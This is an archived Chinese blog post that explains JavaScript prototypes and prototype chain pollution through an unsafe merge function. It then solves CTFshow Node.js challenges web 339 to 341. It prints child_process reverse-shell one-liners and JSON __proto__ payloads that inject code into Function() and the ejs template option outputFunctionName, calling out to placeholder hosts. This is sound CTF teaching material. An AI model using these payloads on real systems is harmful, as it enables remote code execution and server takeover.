---
title: '[nodejs从原型链污染到RCE]'
author: cl1mb3r
blog_name: cl1mb3r的小站
blog_url: https://c11mb3r.github.io/
source_url: https://c11mb3r.github.io/2024/03/11/nodejs%E4%BB%8E%E5%8E%9F%E5%9E%8B%E9%93%BE%E6%B1%A1%E6%9F%93%E5%88%B0RCE
published_at: '2024-03-11'
archived_at: '2027-01-01'
category: 01-web-security
tags: []
summary: JS中的原型和原型链 原型 function Foo(name,age){ this.name = name; this.age = age;} Foo函数的内容，就是Foo类的构造函数，this.name，this.age就是Foo类的一个属性。
  一个类中必然有一个方法，类似属性，我们可以将方法定义在构造函数内部：...
license: 版权归原作者所有
content_hash: sha256:b719fdbafa123ac073dd5002e66f38ea8d085549c00b401d16961eeebf9e1053
---

> **原文标题**：[nodejs从原型链污染到RCE]
> **作者 / 博客**：cl1mb3r（[cl1mb3r的小站](https://c11mb3r.github.io/)）
> **原文链接**：<https://c11mb3r.github.io/2024/03/11/nodejs%E4%BB%8E%E5%8E%9F%E5%9E%8B%E9%93%BE%E6%B1%A1%E6%9F%93%E5%88%B0RCE>
> **发布日期**：2024-03-11 ｜ **归档日期**：2027-01-01
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

# JS中的原型和原型链

# 原型

```js
function Foo(name,age){
    this.name = name;
    this.age = age;
}
```

`Foo`函数的内容，就是`Foo类`的构造函数，`this.name`，`this.age`就是`Foo`类的一个属性。

一个类中必然有一个方法，类似属性，我们可以将方法定义在构造函数内部：

```js
function Foo(name,age){
    this.name = name;
    this.age = age;
    this.show = function(){
        console.log(this.name);
    }
}
(new Foo()).show();
```

但是这样写的话，我们每次构造一个`Foo`对象时都会执行依次`this.show=function()`，这个`show`方法实际上是绑定在对象上而不是绑定在类中。

我们希望创建类`Foo`只创建依次`show`方法，这时候我们就需要使用原型`prototype`了

```js
function Foo(name,age){
    this.name = name;
    this.age = age;
}

Foo.prototype.show = function(){
    console.log(this.name);
}

var foo = new Foo();
foo.show();
```

我们认为原型`prototype`是类`Foo`的一个属性，而所有用`Foo`类实例化的对象，都将拥有这个属性中的所有内容，包括变量和方法。比如上述代码中的`foo`对象，其天生就具有`foo.show()`方法。

我们可以通过`Foo.prototype`来访问`Foo`类的原型，但是`Foo`实例化出来的对象，是不能通过`prototype`访问原型的。这时候，就需要`__proto__`.

一个`Foo`类实例化出来的`foo`对象，可以通过`foo.__proto__`来访问`Foo`类原型，也就是说。

```js
foo.__proto__ == Foo.prototype
```

# 原型链

所有类对象在实例化的时候将会拥有`prototype`中的属性和方法，这个特性被用来实现JS中的继承机制。

```js
var util = require('util');

function Base(){
    this.name = "base";
}

function Sub(){
    this.name = "sub";
}

Base.prototype.baseFunc = function(){
    console.log(this.name);
}

Object.prototype.objFunc = function(){
    console.log("Hello object");
}

util.inherits(Sub,Base);

var objBase = new Base();
objBase.baseFunc();
objBase.objFunc();
console.log(objBase);

var objSub = new Sub();
objSub.baseFunc();
console.log(objSub);
console.log(objSub.__proto__.__proto__.__proto__);
```

```bash
$ node class.js
base
Hello object
Base { name: 'base' }
sub
Sub { name: 'sub' }
{ objFunc: [Function] }
```

因为对象的`__proto__`属性指向构造函数的`prototype`属性，并且当访问对象不存在的属性时，会从它的构造函数的`prototype`去寻找

首先，`objSub.__proto__ == Sub.prototype`，如果我们尝试访问`objSub.objFunc()`，由于**Sub**类不存在该方法，于是从`Sub.prototype`寻找，`Sub.prototype`也没有该方法。由于`util.inherits(Sub,Base)`，**Sub**继承了**Base**，于是从`Base.prototype`寻找，也没有。最后找到了`Object.prototype`有该方法。该过程就形成了一条JS原型链。

# 原型链污染

通过前面的初步了解，我们已经知道`foo.__proto__ => Foo.prototype`，那么，如果我们修改了`foo.__proto__`中的值，是不是就能修改**Foo**类呢

```js
// foo是一个简单的JavaScript对象
let foo = {bar: 1}

// foo.bar 此时为1
console.log(foo.bar)

// 修改foo的原型（即Object）
foo.__proto__.bar = 2

// 由于查找顺序的原因，foo.bar仍然是1
console.log(foo.bar)

// 此时再用Object创建一个空的zoo对象
let zoo = {}

// 查看zoo.bar
console.log(zoo.bar)
```

我们通过修改了`foo`的原型`foo.__proto__.bar = 2`，而`foo`是一个`Object`类的实例，所以实际上是修改了`Object`这个类，给这个类增加了一个属性**bar**，值为2

而我们后面又用`Object`类创建了一个`zoo`对象`{}`，虽然创建时为空，但是因为对象有类`Object`中的所有属性和方法，所以自然有`bar = 2`这个属性了.

```js
function Foo(){
}

var foo = new Foo();
console.log(foo.bar);
foo.__proto__.bar = 2;
console.log(foo.__proto__);
console.log(foo);
var zoo = new Foo();
console.log(zoo.bar);
```

```bash
$ node test.js
undefined
Foo { bar: 2 }
Foo {}
2
```

可以**Foo**类中本来没有**bar**这个属性，而我们通过修改`foo.__proto__`即**Foo**得原型来使**Foo**类多了一个**bar**属性，值为2

那么，在一个应用中，如果攻击者控制并修改了一个**对象**的**原型**，那么可以影响所有和这个对象来自同一个类、父祖类，这个攻击方式就是**原型链污染**

# 原型链污染触发示例

常见与`merge`,`clone`,`copy`,`数组赋值`等通过数组键名来赋值的情况。

```js
function merge(target, source) {
    for (let key in source) {
        if (key in source && key in target) {
            merge(target[key], source[key])
        } else {
            target[key] = source[key]
        }
    }
}
```

在合并的过程中，存在`target[key] = source[key]`进行**键值**赋值的情况，这里的`key`如果是`__proto__`，那么就可能存在原型链污染的情况，用如下代码测试

```js
let o1 = {};
let o2 = {a:1,"__proto__":{b:2}};
merge(o1,o2);
console.log(o1.a,o1.b);

o3 = {};
console.log(o3.b);
```

```bash
$ node test.js
1 2
undefined
```

# nodejs命令执行

```js
global.process.mainModule.require('child_process').exec('bash -c "bash -i >& /dev/tcp/your_vps/8888 0>&1"')
global.process.mainModule.constructor._load('child_process').exec('bash -c "bash -i >& /dev/tcp/your_vps/8888 0>&1"')
```

# 题目分析

## web 339

```js
// login.js
var express = require('express');
var router = express.Router();
var utils = require('../utils/common');

function User(){
  this.username='';
  this.password='';
}
function normalUser(){
  this.user
}

/* GET home page.  */
router.post('/', require('body-parser').json(),function(req, res, next) {
  res.type('html');
  var flag='flag_here';
  var secert = {};
  var sess = req.session;
  let user = {};
  utils.copy(user,req.body);
  if(secert.ctfshow===flag){
    res.end(flag);
  }else{
    return res.json({ret_code: 2, ret_msg: '登录失败'+JSON.stringify(user)});
  }

});

module.exports = router;
```

```js
//api.js
var express = require('express');
var router = express.Router();
var utils = require('../utils/common');

/* GET home page.  */
router.post('/', require('body-parser').json(),function(req, res, next) {
  res.type('html');
  res.render('api', { query: Function(query)(query)});

});

module.exports = router;
```

在`api.js`中发现危险函数。

> 表达式 Function(query)(query) 的作用是将字符串 query 解析为一个函数，并将其执行。换句话说，它将字符串 query 当作函数体来解析，并立即执行。这样的写法常用于动态执行字符串形式的 JavaScript 代码。

那么，我们考虑污染`query`，实现RCE。

payload：

```json
{"__proto__":{"query":"return global.process.mainModule.constructor._load('child_process').exec('bash -c \"bash -i >& /dev/tcp/ip/port 0>&1\"')"}}
```

在登陆处抓包，修改后发送payload，然后访问`/api`路由触发payload实现RCE。

## web 340

同上

## web 341

ejs RCE

payload:

```json
{"__proto__":{"__proto__":{"outputFunctionName":"_tmp1;global.process.mainModule.require('child_process').exec('bash -c \"bash -i >& /dev/tcp/111.11.111.111/11111 0>&1\"');var __tmp2"}}}
```
